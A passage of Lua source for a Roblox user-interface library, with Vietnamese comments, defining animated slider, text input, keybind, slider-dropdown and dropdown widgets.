		Parent = rail, AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.new(0, 5, 0.5, 0),
		Size = UDim2.fromOffset(10, 10), BackgroundColor3 = Theme.Accent, BorderSizePixel = 0,
	}, { Round(), Stroke(Theme.Accent, 4, 1) })
	local dotStroke = dot:FindFirstChildOfClass("UIStroke")

	local function Rnd(n)
		local m = 10 ^ S.Rounding
		return math.floor(n * m + 0.5) / m
	end
	function S:SetValue(v, force, smooth)
		v = Rnd(math.clamp(tonumber(v) or S.Min, S.Min, S.Max))
		local changed = v ~= self.Value
		self.Value = v
		local frac = (S.Max == S.Min) and 0 or (v - S.Min) / (S.Max - S.Min)
		if not editing then valLbl.Text = tostring(v) .. suffix end
		local dp = UDim2.new(frac, 5 - 10 * frac, 0.5, 0)
		local fs = UDim2.new(frac, 0, 1, 0)
		if smooth then
			TweenS(dot, 0.08, Enum.EasingStyle.Quad, Enum.EasingDirection.Out, { Position = dp })
			TweenS(fill, 0.08, Enum.EasingStyle.Quad, Enum.EasingDirection.Out, { Size = fs })
		else
			dot.Position = dp
			fill.Size = fs
		end
		if changed or force then Fire(self, v) end
	end

	do
		local valHover = false
		Connect(valLbl.MouseEnter, function()
			valHover = true
			if not editing then Tween(valLbl, 0.15, { BackgroundTransparency = 0.9 }) end
		end)
		Connect(valLbl.MouseLeave, function()
			valHover = false
			if not editing then Tween(valLbl, 0.15, { BackgroundTransparency = 1 }) end
		end)
		Connect(valLbl.Focused, function()
			editing = true
			valLbl.Text = "" -- xoa so cu, nguoi choi go so moi luon
			Tween(valLbl, 0.15, { BackgroundTransparency = 0.5, BackgroundColor3 = Theme.InputFocused, TextTransparency = 0 })
			TweenS(valStroke, 0.2, Enum.EasingStyle.Quad, Enum.EasingDirection.Out, { Transparency = 0.2 })
		end)
		Connect(valLbl.FocusLost, function()
			editing = false
			local n = tonumber(valLbl.Text)
			if n then
				S:SetValue(n, false, true)
			end
			valLbl.Text = tostring(S.Value) .. suffix
			Tween(valLbl, 0.15, { BackgroundTransparency = valHover and 0.9 or 1, BackgroundColor3 = Theme.Input, TextTransparency = 0.2 })
			TweenS(valStroke, 0.2, Enum.EasingStyle.Quad, Enum.EasingDirection.Out, { Transparency = 1 })
		end)
		Connect(valLbl:GetPropertyChangedSignal("Text"), function()
			if not editing then return end
			local clean = valLbl.Text:gsub("[^%d%.%-]", "")
			if clean ~= valLbl.Text then valLbl.Text = clean end
		end)
	end

	local dragging, hovering = false, false
	local function Grow(on)
		if on then
			TweenS(dot, 0.3, Enum.EasingStyle.Back, Enum.EasingDirection.Out, { Size = UDim2.fromOffset(16, 16) })
			TweenS(dotStroke, 0.2, Enum.EasingStyle.Quad, Enum.EasingDirection.Out, { Transparency = 0.65 })
		else
			local s = hovering and 12 or 10
			TweenS(dot, 0.3, Enum.EasingStyle.Back, Enum.EasingDirection.Out, { Size = UDim2.fromOffset(s, s) })
			TweenS(dotStroke, 0.25, Enum.EasingStyle.Quad, Enum.EasingDirection.Out, { Transparency = 1 })
		end
	end
	local function FromX(x)
		local w = rail.AbsoluteSize.X - 10
		if w <= 0 then return end
		local frac = math.clamp((x - rail.AbsolutePosition.X - 5) / w, 0, 1)
		S:SetValue(S.Min + (S.Max - S.Min) * frac, false, true)
	end
	Connect(rail.MouseEnter, function()
		hovering = true
		if not dragging then Grow(false) end
	end)
	Connect(rail.MouseLeave, function()
		hovering = false
		if not dragging then Grow(false) end
	end)
	Connect(rail.InputBegan, function(i)
		if i.UserInputType == Enum.UserInputType.MouseButton1 or i.UserInputType == Enum.UserInputType.Touch then
			dragging = true
			Grow(true)
			FromX(i.Position.X)
		end
	end)
	Connect(UIS.InputChanged, function(i)
		if dragging and (i.UserInputType == Enum.UserInputType.MouseMovement or i.UserInputType == Enum.UserInputType.Touch) then
			FromX(i.Position.X)
		end
	end)
	Connect(UIS.InputEnded, function(i)
		if i.UserInputType == Enum.UserInputType.MouseButton1 or i.UserInputType == Enum.UserInputType.Touch then
			if dragging then
				dragging = false
				Grow(false)
			end
		end
	end)
	local saved = ConfigValue(idx)
	if type(saved) ~= "number" then saved = cfg.Default or S.Min end
	S:SetValue(saved, true)
	S.Idx = idx
	Library.Options[idx] = S
	return S
end

-- INPUT: vong sang mo rong ra khi focus, gach duoi chay tu giua
function Elements:AddInput(idx, cfg)
	local I = NewOption("Input", cfg)
	local saved = ConfigValue(idx)
	I.Value = (saved ~= nil) and tostring(saved) or (cfg.Default or "")
	local el = Element(self.Container, cfg.Title, cfg.Description, 176, cfg.Icon)
	local box = Create("Frame", {
		Parent = el, AnchorPoint = Vector2.new(1, 0.5), Position = UDim2.new(1, -12, 0.5, 0),
		Size = UDim2.fromOffset(160, 26), BackgroundColor3 = Theme.Input, BackgroundTransparency = 0.9, BorderSizePixel = 0,
	}, { Corner(5), Stroke(Theme.InElementBorder, 1, 0.5) })
	local boxStroke = box:FindFirstChildOfClass("UIStroke")
	local ring = Create("Frame", {
		Parent = box, AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.fromScale(0.5, 0.5),
		Size = UDim2.new(1, -4, 1, -4), BackgroundTransparency = 1, BorderSizePixel = 0,
	}, { Corner(8), Stroke(Theme.Accent, 2, 1) })
	local ringStroke = ring:FindFirstChildOfClass("UIStroke")
	local tb = Create("TextBox", {
		Parent = box, Position = UDim2.fromOffset(8, 0), Size = UDim2.new(1, -16, 1, 0), BackgroundTransparency = 1,
		ClearTextOnFocus = false, Text = I.Value, PlaceholderText = cfg.Placeholder or "",
		PlaceholderColor3 = Color3.fromRGB(140, 140, 140), TextColor3 = Theme.Text, TextSize = 12,
		FontFace = GetFont(), TextXAlignment = Enum.TextXAlignment.Left, ClipsDescendants = true,
	})
	local indicator = Create("Frame", {
		Parent = box, AnchorPoint = Vector2.new(0.5, 1), Position = UDim2.new(0.5, 0, 1, 0),
		Size = UDim2.new(1, -8, 0, 1), BackgroundColor3 = Theme.InputIndicator, BorderSizePixel = 0,
	})
	-- bam vao o nhap: xoa text cu; neu bo ra ma chua go gi thi tra lai gia tri cu
	local prevText, typed, restoreTo = I.Value, false, nil
	Connect(tb.Focused, function()
		prevText, typed = I.Value, false
		tb.Text = ""
		Tween(box, 0.2, { BackgroundColor3 = Theme.InputFocused, BackgroundTransparency = 0.5 })
		Tween(boxStroke, 0.2, { Color = Theme.Accent, Transparency = 0.2 })
		TweenS(ring, 0.35, Enum.EasingStyle.Back, Enum.EasingDirection.Out, { Size = UDim2.new(1, 8, 1, 8) })
		TweenS(ringStroke, 0.25, Enum.EasingStyle.Quad, Enum.EasingDirection.Out, { Transparency = 0.5 })
		indicator.BackgroundColor3 = Theme.Accent
		indicator.Size = UDim2.new(0, 0, 0, 2)
		Tween(indicator, 0.3, { Size = UDim2.new(1, -8, 0, 2) })
	end)
	Connect(tb.FocusLost, function()
		Tween(box, 0.2, { BackgroundColor3 = Theme.Input, BackgroundTransparency = 0.9 })
		Tween(boxStroke, 0.2, { Color = Theme.InElementBorder, Transparency = 0.5 })
		TweenS(ring, 0.25, Enum.EasingStyle.Quint, Enum.EasingDirection.Out, { Size = UDim2.new(1, -4, 1, -4) })
		TweenS(ringStroke, 0.25, Enum.EasingStyle.Quad, Enum.EasingDirection.Out, { Transparency = 1 })
		Tween(indicator, 0.25, { Size = UDim2.new(1, -8, 0, 1), BackgroundColor3 = Theme.InputIndicator })
		if not typed then
			if tb.Text ~= prevText then
				restoreTo = prevText
				tb.Text = prevText
			end
			I.Value = prevText
			return
		end
		I.Value = tb.Text
		if cfg.Finished then Fire(I, I.Value) end
	end)
	Connect(tb:GetPropertyChangedSignal("Text"), function()
		if cfg.Numeric then
			local clean = tb.Text:gsub("[^%d%.%-]", "")
			if clean ~= tb.Text then tb.Text = clean return end
		end
		if restoreTo ~= nil and tb.Text == restoreTo then restoreTo = nil return end
		if tb:IsFocused() and not typed then
			if tb.Text == "" then return end
			typed = true
		end
		I.Value = tb.Text
		if not cfg.Finished then Fire(I, I.Value) end
	end)
	function I:SetValue(v) tb.Text = tostring(v) end
	if saved ~= nil then Fire(I, I.Value) end
	I.Idx = idx
	Library.Options[idx] = I
	return I
end

-- KEYBIND: bam vao -> xoa phim cu, hien "..." mo; nhan phim bat ky de gan phim moi
local KeyDisplay = {
	LeftControl = "Left Ctrl", RightControl = "Right Ctrl",
	LeftShift = "Left Shift", RightShift = "Right Shift",
	LeftAlt = "Left Alt", RightAlt = "Right Alt",
	Return = "Enter", Backspace = "Backspace", Escape = "Esc",
}
local function KeyLabel(name) return KeyDisplay[name] or name end

function Elements:AddKeybind(idx, cfg)
	local K = NewOption("Keybind", cfg)
	-- Value luon la TEN phim (string) de luu JSON duoc
	local function Valid(v)
		if typeof(v) == "EnumItem" then v = v.Name end
		if type(v) ~= "string" then return nil end
		local ok, kc = pcall(function() return Enum.KeyCode[v] end)
		if ok and kc and kc ~= Enum.KeyCode.Unknown then return kc.Name end
		return nil
	end
	K.Value = Valid(ConfigValue(idx)) or Valid(cfg.Default) or "LeftControl"

	local el = Element(self.Container, cfg.Title, cfg.Description, 118, cfg.Icon)
	local box = Create("Frame", {
		Parent = el, AnchorPoint = Vector2.new(1, 0.5), Position = UDim2.new(1, -12, 0.5, 0),
		Size = UDim2.fromOffset(100, 26), BackgroundColor3 = Theme.Input, BackgroundTransparency = 0.9, BorderSizePixel = 0,
	}, { Corner(5), Stroke(Theme.InElementBorder, 1, 0.5) })
	local boxStroke = box:FindFirstChildOfClass("UIStroke")
	local lbl = Create("TextLabel", {
		Parent = box, Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1, Text = KeyLabel(K.Value),
		TextSize = 12, FontFace = GetFont(), TextColor3 = Theme.Text, TextTransparency = 0,
		TextTruncate = Enum.TextTruncate.AtEnd,
	})

	local listening = false
	local function Render()
		if listening then
			lbl.Text = "..."
			Tween(lbl, 0.15, { TextTransparency = 0.6 })
			Tween(boxStroke, 0.15, { Color = Theme.Accent, Transparency = 0.2 })
		else
			lbl.Text = KeyLabel(K.Value)
			Tween(lbl, 0.15, { TextTransparency = 0 })
			Tween(boxStroke, 0.15, { Color = Theme.InElementBorder, Transparency = 0.5 })
		end
	end

	-- BindCount > 0: UI dang cho gan phim -> phim an/hien UI bi tam khoa (giam sau 1 nhip de tranh kich hoat nham)
	local function EndListen()
		if not listening then return end
		listening = false
		task.defer(function() Library.BindCount = math.max((Library.BindCount or 1) - 1, 0) end)
	end
	local function Cancel()
		EndListen()
		Render()
	end

	function K:SetValue(v)
		local name = Valid(v)
		if not name then return end
		self.Value = name
		EndListen()
		Render()
		Fire(self, name)
	end

	HitOverlay(el, function()
		if listening then
			Cancel()
			return
		end
		if Library._cancelBind then Library._cancelBind() end
		Library._cancelBind = Cancel
		listening = true
		Library.BindCount = (Library.BindCount or 0) + 1
		Render()
	end)

	Connect(UIS.InputBegan, function(input)
		if not listening then return end
		if input.UserInputType ~= Enum.UserInputType.Keyboard then return end
		if input.KeyCode == Enum.KeyCode.Unknown then return end
		if UIS:GetFocusedTextBox() then return end
		K:SetValue(input.KeyCode.Name)
	end)

	Fire(K, K.Value) -- dong bo gia tri mac dinh / da luu ra ngoai (Idx chua gan -> khong ghi file)
	K.Idx = idx
	Library.Options[idx] = K
	return K
end

-- SLIDER DROPDOWN: bam vao -> khung truot xuong (day cac element phia duoi), ben trong la danh sach slider
-- cfg: Title, Description, Open (mo san), Summary (false = tat dong tom tat gia tri), Callback(values, name, value)
--      Items = { { Name, Min, Max, Default, Rounding, Suffix }, ... }
-- Value = { [Name] = number }  (luu config duoc)
function Elements:AddSliderDropdown(idx, cfg)
	local K = NewOption("SliderDropdown", cfg)
	local items = cfg.Items or {}
	local saved = ConfigValue(idx)
	if type(saved) ~= "table" then saved = {} end
	K.Value = {}
	K.Opened = false

	local el, _, descLbl, holder = Element(self.Container, cfg.Title, cfg.Description, 36, cfg.Icon)
	local baseDesc = cfg.Description or ""
	local ROW_H, ROW_GAP, PAD_T, PAD_B = 44, 4, 2, 12
	local n = #items
	local BODY_H = n * ROW_H + math.max(n - 1, 0) * ROW_GAP + PAD_T + PAD_B

	-- mui ten (xoay 180 do khi mo)
	local chev = Create("Frame", {
		Parent = el, AnchorPoint = Vector2.new(1, 0.5), Position = UDim2.new(1, -14, 0, 17),
		Size = UDim2.fromOffset(10, 10), BackgroundTransparency = 1,
	})
	for _, c in ipairs({ { -2.1, 45 }, { 2.1, -45 } }) do
		Create("Frame", {
			Parent = chev, AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.new(0.5, c[1], 0.5, 1),
			Size = UDim2.fromOffset(6, 1), Rotation = c[2], BackgroundColor3 = Theme.Text, BackgroundTransparency = 0.2, BorderSizePixel = 0,
		})
	end

	-- phan than: nam duoi header, cao 0 luc dong; el tu gian (AutomaticSize) nen cac element duoi bi day xuong
	local headerH = 34
	local body = Create("Frame", {
		Parent = el, Position = UDim2.fromOffset(0, headerH), Size = UDim2.new(1, 0, 0, 0),
		BackgroundTransparency = 1, BorderSizePixel = 0, ClipsDescendants = true, Visible = false,
	})
	-- content co chieu cao co dinh, neo day vao body: body co/gian thi ca list truot theo (khong chi bi cat)
	local content = Create("Frame", {
		Parent = body, AnchorPoint = Vector2.new(0, 1), Position = UDim2.fromScale(0, 1),
		Size = UDim2.new(1, 0, 0, BODY_H), BackgroundTransparency = 1, BorderSizePixel = 0,
	}, {
		Create("UIListLayout", { Padding = UDim.new(0, ROW_GAP), SortOrder = Enum.SortOrder.LayoutOrder }),
		Create("UIPadding", {
			PaddingLeft = UDim.new(0, 12), PaddingRight = UDim.new(0, 12),
			PaddingTop = UDim.new(0, PAD_T), PaddingBottom = UDim.new(0, PAD_B),
		}),
	})

	-- cac hang slider
	local rows, byName = {}, {}
	for i, it in ipairs(items) do
		local r = {
			name = it.Name or ("Item " .. i), min = it.Min or 0, max = it.Max or 100,
			rounding = it.Rounding or 0, suffix = it.Suffix or "", default = it.Default,
		}
		r.cell = Create("Frame", { Parent = content, Size = UDim2.new(1, 0, 0, ROW_H), BackgroundTransparency = 1, LayoutOrder = i })
		r.card = Create("CanvasGroup", { Parent = r.cell, Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1 })
		NewLabel(r.card, r.name, 13, Enum.FontWeight.Regular, Theme.Text, 0, {
			Size = UDim2.new(1, -64, 0, 18), AutomaticSize = Enum.AutomaticSize.None, TextWrapped = false,
		})
		r.valLbl = NewLabel(r.card, "", 12, Enum.FontWeight.Regular, Theme.Text, 0.2, {
			AnchorPoint = Vector2.new(1, 0), Position = UDim2.new(1, 0, 0, 0), Size = UDim2.fromOffset(60, 18),
			AutomaticSize = Enum.AutomaticSize.None, TextWrapped = false, TextXAlignment = Enum.TextXAlignment.Right,
		})
		r.rail = Create("Frame", {
			Parent = r.card, Position = UDim2.fromOffset(0, 22), Size = UDim2.new(1, 0, 0, 18), BackgroundTransparency = 1,
		})
		local line = Create("Frame", {
			Parent = r.rail, AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.fromScale(0.5, 0.5),
			Size = UDim2.new(1, -10, 0, 2), BackgroundColor3 = Theme.SliderRail, BorderSizePixel = 0,
		}, { Round() })
		r.fill = Create("Frame", {
			Parent = line, Size = UDim2.new(0, 0, 1, 0), BackgroundColor3 = Theme.Accent, BorderSizePixel = 0,
		}, { Round() })
		r.dot = Create("Frame", {
			Parent = r.rail, AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.new(0, 5, 0.5, 0),
			Size = UDim2.fromOffset(10, 10), BackgroundColor3 = Theme.Accent, BorderSizePixel = 0,
		}, { Round(), Stroke(Theme.Accent, 4, 1) })
		r.dotStroke = r.dot:FindFirstChildOfClass("UIStroke")
		rows[i] = r
		byName[r.name] = r
	end

	-- dong tom tat gia tri o header
	local function Summary()
		if cfg.Summary == false then return end
		local parts = {}
		for _, r in ipairs(rows) do
			table.insert(parts, r.name .. " " .. tostring(K.Value[r.name]) .. r.suffix)
		end
		local s = table.concat(parts, "  |  ")
		descLbl.Text = (baseDesc ~= "" and (baseDesc .. "\n") or "") .. s
		descLbl.Visible = s ~= "" or baseDesc ~= ""
	end

	local function Apply(r, v, smooth)
		local m = 10 ^ r.rounding
		v = math.clamp(tonumber(v) or r.min, r.min, r.max)
		v = math.floor(v * m + 0.5) / m
		K.Value[r.name] = v
		local frac = (r.max == r.min) and 0 or (v - r.min) / (r.max - r.min)
		r.valLbl.Text = tostring(v) .. r.suffix
		local dp = UDim2.new(frac, 5 - 10 * frac, 0.5, 0)
		local fs = UDim2.new(frac, 0, 1, 0)
		if smooth then
			TweenS(r.dot, 0.08, Enum.EasingStyle.Quad, Enum.EasingDirection.Out, { Position = dp })
			TweenS(r.fill, 0.08, Enum.EasingStyle.Quad, Enum.EasingDirection.Out, { Size = fs })
		else
			r.dot.Position = dp
			r.fill.Size = fs
		end
		return v
	end

	local function SetItem(r, v, smooth)
		local old = K.Value[r.name]
		local nv = Apply(r, v, smooth)
		Summary()
		if nv ~= old then Fire(K, K.Value, r.name, nv) end
	end

	for _, r in ipairs(rows) do
		local v = saved[r.name]
		if type(v) ~= "number" then v = r.default or r.min end
		Apply(r, v, false)
	end
	Summary()

	function K:SetItem(name, v)
		local r = byName[name]
		if r then SetItem(r, v, true) end
	end
	function K:GetItem(name) return self.Value[name] end
	function K:SetValue(t)
		if type(t) ~= "table" then return end
		for name, v in pairs(t) do
			local r = byName[name]
			if r then SetItem(r, v, true) end
		end
	end

	-- keo slider (1 bo xu ly chung cho moi hang)
	local active
	local function Grow(r, on)
		if on then
			TweenS(r.dot, 0.3, Enum.EasingStyle.Back, Enum.EasingDirection.Out, { Size = UDim2.fromOffset(16, 16) })
			TweenS(r.dotStroke, 0.2, Enum.EasingStyle.Quad, Enum.EasingDirection.Out, { Transparency = 0.65 })
		else
			TweenS(r.dot, 0.3, Enum.EasingStyle.Back, Enum.EasingDirection.Out, { Size = UDim2.fromOffset(10, 10) })
			TweenS(r.dotStroke, 0.25, Enum.EasingStyle.Quad, Enum.EasingDirection.Out, { Transparency = 1 })
		end
	end
	local function FromX(r, x)
		local w = r.rail.AbsoluteSize.X - 10
		if w <= 0 then return end
		local frac = math.clamp((x - r.rail.AbsolutePosition.X - 5) / w, 0, 1)
		SetItem(r, r.min + (r.max - r.min) * frac, true)
	end
	for _, r in ipairs(rows) do
		Connect(r.rail.InputBegan, function(i)
			if i.UserInputType == Enum.UserInputType.MouseButton1 or i.UserInputType == Enum.UserInputType.Touch then
				active = r
				Grow(r, true)
				FromX(r, i.Position.X)
			end
		end)
	end
	Connect(UIS.InputChanged, function(i)
		if active and (i.UserInputType == Enum.UserInputType.MouseMovement or i.UserInputType == Enum.UserInputType.Touch) then
			FromX(active, i.Position.X)
		end
	end)
	Connect(UIS.InputEnded, function(i)
		if active and (i.UserInputType == Enum.UserInputType.MouseButton1 or i.UserInputType == Enum.UserInputType.Touch) then
			Grow(active, false)
			active = nil
		end
	end)

	-- header: chi phan header nhan click (khong phu len cac slider ben duoi)
	local hit = Create("TextButton", {
		Parent = el, Position = UDim2.fromOffset(0, 0), Size = UDim2.new(1, 0, 0, headerH), BackgroundTransparency = 1,
		Text = "", AutoButtonColor = false, BorderSizePixel = 0, ZIndex = 10,
	})
	local function Relayout()
		headerH = math.max(34, holder.AbsoluteSize.Y)
		hit.Size = UDim2.new(1, 0, 0, headerH)
		body.Position = UDim2.fromOffset(0, headerH)
		chev.Position = UDim2.new(1, -14, 0, headerH / 2)
	end
	Connect(holder:GetPropertyChangedSignal("AbsoluteSize"), Relayout)
	Relayout()
	Connect(hit.MouseEnter, function() Tween(el, 0.1, { BackgroundTransparency = 0.83 }) end)
	Connect(hit.MouseLeave, function() Tween(el, 0.1, { BackgroundTransparency = 0.87 }) end)
	Connect(hit.MouseButton1Down, function() Tween(el, 0.1, { BackgroundTransparency = 0.9 }) end)
	Connect(hit.MouseButton1Up, function() Tween(el, 0.1, { BackgroundTransparency = 0.83 }) end)

	-- mo / dong: body truot xuong, cac hang truot + hien lan luot
	local token = 0
	local function SetOpen(v)
		if v == K.Opened then return end
		K.Opened = v
		token += 1
		local my = token
		if v then
			body.Visible = true
			TweenS(body, 0.5, Enum.EasingStyle.Quint, Enum.EasingDirection.Out, { Size = UDim2.new(1, 0, 0, BODY_H) })
			TweenS(chev, 0.4, Enum.EasingStyle.Back, Enum.EasingDirection.Out, { Rotation = 180 })
			for i, r in ipairs(rows) do
				r.card.GroupTransparency = 1
				r.card.Position = UDim2.fromOffset(0, -14)
				task.delay(0.06 * (i - 1), function()
					if token ~= my or Library.Unloaded then return end
					TweenS(r.card, 0.35, Enum.EasingStyle.Quint, Enum.EasingDirection.Out, {
						GroupTransparency = 0, Position = UDim2.fromOffset(0, 0),
					})
				end)
			end
		else
			-- nguoc lai luc mo: hang cuoi truot len + mo dan truoc, hang dau sau cung, trong khi khung co dan len
			local cnt = #rows
			for i, r in ipairs(rows) do
				task.delay(0.03 * (cnt - i), function()
					if token ~= my or Library.Unloaded then return end
					TweenS(r.card, 0.45, Enum.EasingStyle.Quint, Enum.EasingDirection.Out, {
						GroupTransparency = 1, Position = UDim2.fromOffset(0, -14),
					})
				end)
			end
			TweenS(chev, 0.35, Enum.EasingStyle.Back, Enum.EasingDirection.Out, { Rotation = 0 })
			local tw = TweenS(body, 0.5, Enum.EasingStyle.Quint, Enum.EasingDirection.Out, { Size = UDim2.new(1, 0, 0, 0) })
			tw.Completed:Connect(function()
				if token == my and not K.Opened then body.Visible = false end
			end)
		end
	end
	Connect(hit.MouseButton1Click, function() SetOpen(not K.Opened) end)
	function K:Open() SetOpen(true) end
	function K:Close() SetOpen(false) end
	function K:Toggle() SetOpen(not K.Opened) end

	Fire(K, K.Value) -- dong bo gia tri mac dinh / da luu ra ngoai (Idx chua gan -> khong ghi file)
	K.Idx = idx
	Library.Options[idx] = K
	if cfg.Open then SetOpen(true) end
	return K
end

-- DROPDOWN: danh sach bung xuong, muc truot vao lan luot, mui ten xoay
function Elements:AddDropdown(idx, cfg)
	local D = NewOption("Dropdown", cfg)
	D.Values = cfg.Values or {}
	D.Multi = cfg.Multi and true or false
	D.Value = D.Multi and {} or nil
	-- ClickOrder (chi Multi): true = phan gioi thieu (Description) cua dropdown hien item da chon theo luot: item 1 -> item 2 -> ...; false = nhu cu
	D.ClickOrder = (D.Multi and cfg.ClickOrder) and true or false
	D.Order = {}
	local function SyncOrder(arr)
		local order, seen = {}, {}
		local function add(v)
			if D.Value[v] and not seen[v] then
				seen[v] = true
				table.insert(order, v)
			end
		end
		if arr and #arr > 0 then
			for _, v in ipairs(arr) do add(v) end
		else
			for _, v in ipairs(D.Order) do add(v) end
		end
		for _, v in ipairs(D.Values) do add(v) end
		D.Order = order
	end
	local el, _, descLbl = Element(self.Container, cfg.Title, cfg.Description, 136, cfg.Icon)
	local baseDesc = cfg.Description or ""
	local box = Create("Frame", {
		Parent = el, AnchorPoint = Vector2.new(1, 0.5), Position = UDim2.new(1, -12, 0.5, 0),
		Size = UDim2.fromOffset(120, 26), BackgroundColor3 = Theme.Input, BackgroundTransparency = 0.9, BorderSizePixel = 0,
	}, { Corner(5), Stroke(Theme.InElementBorder, 1, 0.5) })
	local text = NewLabel(box, "--", 12, Enum.FontWeight.Regular, Theme.Text, 0, {
		Position = UDim2.fromOffset(8, 0), Size = UDim2.new(1, -26, 1, 0), AutomaticSize = Enum.AutomaticSize.None,
		TextWrapped = false, TextTruncate = Enum.TextTruncate.AtEnd,
	})
	local chev = Create("Frame", {
		Parent = box, AnchorPoint = Vector2.new(1, 0.5), Position = UDim2.new(1, -8, 0.5, 0),
		Size = UDim2.fromOffset(10, 10), BackgroundTransparency = 1,
	})
	for _, c in ipairs({ { -2.1, 45 }, { 2.1, -45 } }) do
		Create("Frame", {
			Parent = chev, AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.new(0.5, c[1], 0.5, 1),
			Size = UDim2.fromOffset(6, 1), Rotation = c[2], BackgroundColor3 = Theme.Text, BackgroundTransparency = 0.2, BorderSizePixel = 0,
		})
	end

	local function Display()
		if D.Multi then
			local out = {}
			for _, v in ipairs(D.Values) do if D.Value[v] then table.insert(out, v) end end
			text.Text = #out > 0 and table.concat(out, ", ") or "--"
		else
			text.Text = D.Value ~= nil and tostring(D.Value) or "--"
		end
		-- ClickOrder: ghi thu tu chon vao phan gioi thieu
		if D.Multi and D.ClickOrder then
			local chain = {}
			for _, v in ipairs(D.Order) do if D.Value[v] then table.insert(chain, tostring(v)) end end
			local line = table.concat(chain, " -> ")
			local full = baseDesc
			if line ~= "" then full = (baseDesc ~= "" and (baseDesc .. "\n") or "") .. line end
			descLbl.Text = full
			descLbl.Visible = full ~= ""
		end
	end

	local refresh
	function D:SetValue(v)
		if D.Multi then
			local new = {}
			if type(v) == "table" then
				for k, val in pairs(v) do
					if type(k) == "number" then new[val] = true elseif val then new[k] = true end
				end
			end
			D.Value = new
			SyncOrder(type(v) == "table" and v or nil)
		else
			D.Value = v
		end
		Display()
		if refresh then refresh() end
		Fire(D, D.Value)
	end
	function D:SetValues(vals) D.Values = vals or {} end

	local holder, blocker
	-- [VA 3] connection rieng cho moi lan mo dropdown, khai bao TRUOC Close
	local openConns = {}
	local function Close()
		if not D.Opened then return end
		D.Opened = false
		for _, c in ipairs(openConns) do
			pcall(function() c:Disconnect() end)
		end
		table.clear(openConns)
		TweenS(chev, 0.25, Enum.EasingStyle.Quint, Enum.EasingDirection.Out, { Rotation = 0 })
		if blocker then SafeDestroy(blocker) blocker = nil end
		local h = holder
		holder = nil
		refresh = nil
		if h then
			local st = h:FindFirstChildOfClass("UIStroke")
			if st then TweenS(st, 0.18, Enum.EasingStyle.Quad, Enum.EasingDirection.In, { Transparency = 1 }) end
			local tw = TweenS(h, 0.2, Enum.EasingStyle.Quint, Enum.EasingDirection.In, {
				Size = UDim2.fromOffset(h.Size.X.Offset, 0), BackgroundTransparency = 1,
			})
			tw.Completed:Connect(function() SafeDestroy(h) end)
		end
	end
	local function Open()
		D.Opened = true
		local function C(sig, fn)
			local c = sig:Connect(fn)
			table.insert(openConns, c)
			return c
		end
		TweenS(chev, 0.3, Enum.EasingStyle.Back, Enum.EasingDirection.Out, { Rotation = 180 })
		local gui = GetGui()
		blocker = Create("TextButton", {
			Parent = gui, Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1, Text = "", ZIndex = 49, AutoButtonColor = false,
		})
		C(blocker.MouseButton1Click, Close)
		local n = #D.Values
		local h = math.min(n, 6) * 36 + 4
		local w = 170
		local usc = Library._uiScale or 1
		local bp, bs = box.AbsolutePosition, box.AbsoluteSize
		local vp = gui.AbsoluteSize
		local main = Library[1] and Library[1].Main
		local rightEdge = main and main.AbsolutePosition.X + main.AbsoluteSize.X or (bp.X + bs.X)
		local x = rightEdge + 10
		if x + w * usc > vp.X - 4 then x = (main and main.AbsolutePosition.X or bp.X) - w * usc - 10 end
		x = math.clamp(x, 4, vp.X - w * usc - 4)
		local y = math.clamp(bp.Y + bs.Y / 2 - h * usc / 2, 4, vp.Y - h * usc - 4)
		holder = Create("Frame", {
			Parent = gui, Position = UDim2.fromOffset(x, y), Size = UDim2.fromOffset(w, 0), ZIndex = 50,
			BackgroundColor3 = Color3.fromRGB(185, 205, 225), BackgroundTransparency = Library.PerformanceMode and 0.08 or 0.22, BorderSizePixel = 0, ClipsDescendants = true,
		}, { Corner(10), Stroke(Color3.fromRGB(220, 235, 255), 1, 0.45), Create("UIScale", { Scale = usc }) })
		if not Library.PerformanceMode then
			Create("UIGradient", { Parent = holder, Rotation = 35, Color = ColorSequence.new(Color3.fromRGB(235, 245, 255), Color3.fromRGB(105, 130, 160)), Transparency = NumberSequence.new({ NumberSequenceKeypoint.new(0, 0.78), NumberSequenceKeypoint.new(1, 0.9) }) })
		end
		local myHolder = holder
		TweenS(holder, 0.32, Enum.EasingStyle.Quint, Enum.EasingDirection.Out, {
			Size = UDim2.fromOffset(w, h), Position = UDim2.fromOffset(x, y), BackgroundTransparency = 0.05,
		})
		TweenS(holder:FindFirstChildOfClass("UIStroke"), 0.25, Enum.EasingStyle.Quad, Enum.EasingDirection.Out, { Transparency = 0 })

		local scroll = Create("ScrollingFrame", {
			Parent = holder, Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1, BorderSizePixel = 0,
			ScrollBarThickness = 3, ScrollBarImageColor3 = Color3.new(1, 1, 1), ScrollBarImageTransparency = 0.9,
			CanvasSize = UDim2.new(), AutomaticCanvasSize = Enum.AutomaticSize.Y,
		}, {
			Create("UIListLayout", { Padding = UDim.new(0, 4), SortOrder = Enum.SortOrder.LayoutOrder }),
			Create("UIPadding", {
				PaddingTop = UDim.new(0, 4), PaddingLeft = UDim.new(0, 4), PaddingRight = UDim.new(0, 4), PaddingBottom = UDim.new(0, 4),
			}),
		})
		local items = {}
		for i, v in ipairs(D.Values) do
			local b = Create("TextButton", {
				Parent = scroll, Size = UDim2.new(1, 0, 0, 32), BackgroundColor3 = Color3.new(1, 1, 1),
				BackgroundTransparency = 1, Text = "", AutoButtonColor = false, LayoutOrder = i, BorderSizePixel = 0,
			}, { Corner(5) })
			local lbl = NewLabel(b, tostring(v), 13, Enum.FontWeight.Regular, Theme.Text, 1, {
				Position = UDim2.fromOffset(2, 0), Size = UDim2.new(1, -20, 1, 0), AutomaticSize = Enum.AutomaticSize.None, TextWrapped = false,
			})
			local pill = Create("Frame", {
				Parent = b, AnchorPoint = Vector2.new(0, 0.5), Position = UDim2.new(0, 0, 0.5, 0),
				Size = UDim2.fromOffset(3, 0), BackgroundColor3 = Theme.Accent, BorderSizePixel = 0, Visible = false,
			}, { Corner(2) })
			items[v] = { b = b, pill = pill }
			-- O muc do hoa thap nhat: hien dong bo, khong co stagger animation.
